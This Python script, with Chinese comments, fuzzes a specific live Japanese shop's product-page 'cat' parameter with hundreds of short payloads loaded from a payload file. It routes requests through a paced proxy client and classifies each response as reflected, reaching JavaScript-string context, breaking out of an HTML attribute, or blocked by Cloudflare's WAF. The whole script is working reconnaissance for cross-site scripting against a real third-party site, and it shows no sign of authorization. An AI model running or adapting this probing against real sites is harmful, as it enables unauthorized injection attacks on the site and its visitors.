"""用云端生成的载荷族打 こどもの森，统计"多少能进 JS/属性上下文"。

判定（细化为可测信号）：
  A. 200/404 且载荷原样出现在响应里          -> REFLECT
  B. 200/404 且单引号出现在 'cat': '...' 内  -> JS_CTX
  C. 响应里有未编码的 " 且后面紧跟 >        -> ATTR_BREAK
  D. 403 且 cf-alert                         -> WAF_BLOCK
"""
import json
import re
import sys
from pathlib import Path
from urllib.parse import quote

sys.path.insert(0, "/mnt/c/Heisenberg")
sys.stdout.reconfigure(encoding="utf-8")
from shield.proxy import Client

B = "https://marutaka-iryo.co.jp"
BASE = "/Form/Product/ProductDetail.aspx?shop=0&pid=B53511&bid=main&cat="
PAY = json.loads(Path("/mnt/c/Heisenberg/shield/payloads_cloud.json")
                 .read_text(encoding="utf-8"))["payloads"]

# 只要 2-3 字符的短载荷（4 字符太多，先测短的）
SHORT = [p for p in PAY if 1 <= len(p) <= 3]
print(f"载荷总数 {len(PAY)}，短载荷 {len(SHORT)}")

c = Client(rotate_every=0, min_gap=0.35, max_gap=0.8)
c.new_session()
c.get(B + "/", fetch_site="none")

stats = {"total": 0, "waf": 0, "reflect": 0, "js_ctx": 0, "attr_break": 0,
         "error": 0}
examples = {"waf": [], "js_ctx": [], "attr_break": [], "reflect": []}

for p in SHORT[:400]:
    stats["total"] += 1
    url = B + BASE + quote(p, safe="")
    try:
        r = c.get(url, fetch_site="same-origin", referer=B + "/")
    except Exception:
        stats["error"] += 1
        continue
    t = r.text
    if "cf-alert" in t:
        stats["waf"] += 1
        if len(examples["waf"]) < 6:
            examples["waf"].append(p)
        continue
    # JS 上下文：'cat': 'XXX'
    m = re.search(r"'cat'\s*:\s*'([^']*)'", t)
    jsval = m.group(1) if m else ""
    if jsval and (p in jsval or quote(p, safe="") in jsval):
        stats["js_ctx"] += 1
        if len(examples["js_ctx"]) < 8:
            examples["js_ctx"].append((p, jsval))
    # 属性断裂：出现未编码的引号后紧跟 >
    if '"' in p and re.search(r'"\s*>', t):
        stats["attr_break"] += 1
        if len(examples["attr_break"]) < 6:
            examples["attr_break"].append(p)
    if p and p in t:
        stats["reflect"] += 1
        if len(examples["reflect"]) < 6:
            examples["reflect"].append(p)

print("\n=== 统计")
for k, v in stats.items():
    print(f"  {k:12} {v}")
print("\n=== 样例")
for k, v in examples.items():
    print(f"  {k}: {v[:6]}")

Path("/mnt/c/Heisenberg/shield/payload_stats.json").write_text(
    json.dumps(stats, ensure_ascii=False, indent=1), encoding="utf-8")
